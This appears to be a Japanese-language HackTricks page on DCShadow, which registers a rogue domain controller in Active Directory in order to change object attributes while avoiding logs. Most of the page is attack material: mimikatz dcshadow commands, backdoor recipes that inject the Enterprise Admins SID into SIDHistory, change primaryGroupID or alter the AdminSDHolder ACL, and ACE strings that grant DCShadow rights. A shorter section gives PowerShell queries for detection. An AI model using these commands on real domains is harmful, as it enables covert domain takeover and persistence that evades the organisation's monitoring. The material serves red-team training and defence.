# DCShadow

{{#include ../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="basic-information"></span>基本情報

ADに**新しいドメイン コントローラー**を登録し、それを使って、指定したオブジェクトの**属性を変更**（SIDHistory、SPN など）します。変更に関する**ログ**を一切**残さず**に**変更**できます。**DA権限が必要**で、**ルートドメイン**内にいる必要があります。\
誤ったデータを使用すると、かなり見苦しいログが出力されるので注意してください。<sup>[[2]](#references)</sup>

攻撃を実行するには、mimikatz のインスタンスが2つ必要です。一方で SYSTEM 権限を使って RPC サーバーを起動し（ここで実行する変更を指定します）、もう一方のインスタンスで値をプッシュします。

```bash:mimikatz1 (RPC servers)
!+
!processtoken
lsadump::dcshadow /object:username /attribute:Description /value="My new description"
```

```bash:mimikatz2 (push) - Needs DA or similar
lsadump::dcshadow /push
```

**`elevate::token`** は`mimikatz1`のセッションでは機能しないことに注意してください。これはスレッドの権限を昇格させるものですが、必要なのは**プロセスの権限**の昇格です。\
また、「LDAP」オブジェクトを選択することもできます: `/object:CN=Administrator,CN=Users,DC=JEFFLAB,DC=local`

DA、または次の最小限の権限を持つユーザーから変更をプッシュできます。

- **ドメインオブジェクト**:
  - _DS-Install-Replica_（ドメインでのレプリカの追加/削除）
  - _DS-Replication-Manage-Topology_（レプリケーショントポロジの管理）
  - _DS-Replication-Synchronize_（レプリケーションの同期）
- **構成コンテナー**内の**Sites オブジェクト**（およびその子オブジェクト）:
  - _子の作成と子の削除_
- **DCとして登録されているコンピューター**のオブジェクト:
  - _WriteProperty_（Writeではない）
- **対象オブジェクト**:
  - _WriteProperty_（Writeではない）

[**Set-DCShadowPermissions**](https://github.com/samratashok/nishang/blob/master/ActiveDirectory/Set-DCShadowPermissions.ps1)を使用すると、権限のないユーザーにこれらの権限を付与できます（ログが一部残ることに注意してください）。DA権限を持つ場合に比べると、かなり制限されています。\
たとえば: `Set-DCShadowPermissions -FakeDC mcorp-student1 SAMAccountName root1user -Username student1 -Verbose` マシン _**mcorp-student1**_ にログオンしたユーザー名 _**student1**_ には、オブジェクト _**root1user**_ に対するDCShadow権限があります。

## <span class="translation-source-anchor" id="using-dcshadow-to-create-backdoors"></span>DCShadowを使用したバックドアの作成

```bash:Set Enterprise Admins in SIDHistory to a user
lsadump::dcshadow /object:student1 /attribute:SIDHistory /value:S-1-521-280534878-1496970234-700767426-519
```

```bash:Change PrimaryGroupID (put user as member of Domain Administrators)
lsadump::dcshadow /object:student1 /attribute:primaryGroupID /value:519
```

```bash:Modify ntSecurityDescriptor of AdminSDHolder (give Full Control to a user)
#First, get the ACE of an admin already in the Security Descriptor of AdminSDHolder: SY, BA, DA or -519
(New-Object System.DirectoryServices.DirectoryEntry("LDAP://CN=Admin SDHolder,CN=System,DC=moneycorp,DC=local")).psbase.ObjectSecurity.sddl
#Second, add to the ACE permissions to your user and push it using DCShadow
lsadump::dcshadow /object:CN=AdminSDHolder,CN=System,DC=moneycorp,DC=local /attribute:ntSecurityDescriptor /value:<whole modified ACL>
```

### <span class="translation-source-anchor" id="primary-group-abuse-enumeration-gaps-and-detection"></span>プライマリグループの悪用、列挙の抜け穴、検出

- `primaryGroupID`は、グループの`member`リストとは別の属性です。DCShadow/DSInternalsを使えば直接書き込めます（例：**Domain Admins**に対して`primaryGroupID=512`を設定）。オンボックスのLSASSによる強制はありませんが、ADはユーザーを引き続き**移動**します。PGIDを変更すると、以前のプライマリグループから必ずメンバーシップが削除されます（対象グループが何であっても同じ動作です）。そのため、以前のプライマリグループのメンバーシップを維持することはできません。<sup>[[1]](#references)</sup>
- 既定のツール（`ADUC`、`Remove-ADGroupMember`）では、ユーザーを現在のプライマリグループから削除できないため、通常、PGIDの変更にはディレクトリへの直接書き込み（DCShadow/`Set-ADDBPrimaryGroup`）が必要です。
- メンバーシップの報告には一貫性がありません：
  - プライマリグループから派生するメンバーを**含む**：`Get-ADGroupMember "Domain Admins"`、`net group "Domain Admins"`、ADUC/Admin Center。
  - プライマリグループから派生するメンバーを**含まない**：`Get-ADGroup "Domain Admins" -Properties member`、ADSI Editで`member`を確認する場合、`Get-ADUser <user> -Properties memberOf`。
- プライマリグループ自体が**入れ子になっている**場合、再帰的な確認ではプライマリグループのメンバーを見落とすことがあります（例：ユーザーのPGIDが、Domain Admins内の入れ子グループを指している場合）。`Get-ADGroupMember -Recursive`やLDAPの再帰フィルターでは、再帰処理でプライマリグループを明示的に解決しない限り、そのユーザーは返されません。
- DACLの悪用：攻撃者はユーザーの`primaryGroupID`（またはAdminSDHolderで保護されていないグループの`member`属性）に対する**ReadPropertyを拒否**し、ほとんどのPowerShellクエリから実効メンバーシップを隠すことができます。`net group`では引き続きメンバーシップが解決されます。AdminSDHolderで保護されたグループでは、このような拒否設定はリセットされます。

検出・監視の例：

```powershell
# Find users whose primary group is not the default Domain Users (RID 513)
Get-ADUser -Filter * -Properties primaryGroup,primaryGroupID |
  Where-Object { $_.primaryGroupID -ne 513 } |
  Select-Object Name,SamAccountName,primaryGroupID,primaryGroup
```

```powershell
# Find users where primaryGroupID cannot be read (likely denied via DACL)
Get-ADUser -Filter * -Properties primaryGroupID |
  Where-Object { -not $_.primaryGroupID } |
  Select-Object Name,SamAccountName
```

特権グループを相互確認するには、`Get-ADGroupMember`の出力を`Get-ADGroup -Properties member`またはADSI Editと比較し、`primaryGroupID`や非表示属性による差異を検出します。<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="shadowception---give-dcshadow-permissions-using-dcshadow-no-modified-permissions-logs"></span>Shadowception - DCShadowを使ってDCShadowの権限を付与する（権限変更ログなし）

ユーザーのSIDを持つ次のACEを末尾に追加する必要があります：<sup>[[2]](#references)</sup>

- ドメインオブジェクトの場合：
  - `(OA;;CR;1131f6ac-9c07-11d1-f79f-00c04fc2dcd2;;UserSID)`
  - `(OA;;CR;9923a32a-3607-11d2-b9be-0000f87a36b2;;UserSID)`
  - `(OA;;CR;1131f6ab-9c07-11d1-f79f-00c04fc2dcd2;;UserSID)`
- 攻撃者のコンピューターオブジェクトの場合：`(A;;WP;;;UserSID)`
- 対象ユーザーオブジェクトの場合：`(A;;WP;;;UserSID)`
- Configurationコンテナー内のSitesオブジェクトの場合：`(A;CI;CCDC;;;UserSID)`

オブジェクトの現在のACEを取得するには：`(New-Object System.DirectoryServices.DirectoryEntry("LDAP://DC=moneycorp,DC=local")).psbase.ObjectSecurity.sddl`

この場合、1つだけではなく**複数の変更**を加える必要があります。**mimikatz1セッション**（RPCサーバー）で、変更ごとに **`/stack`パラメーターを使用します**。その後、侵入サーバーに積み重ねたすべての変更を適用するには、**`/push`** を1回だけ実行します。

[**ired.teamのDCShadowに関する詳細情報。**](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/t1207-creating-rogue-domain-controllers-with-dcshadow)<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [TrustedSec - プライマリグループの動作、報告、および悪用に関する考察](https://trustedsec.com/blog/adventures-in-primary-group-behavior-reporting-and-exploitation)
- [2] [ired.teamのDCShadow解説](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/t1207-creating-rogue-domain-controllers-with-dcshadow)

{{#include ../../banners/hacktricks-training.md}}
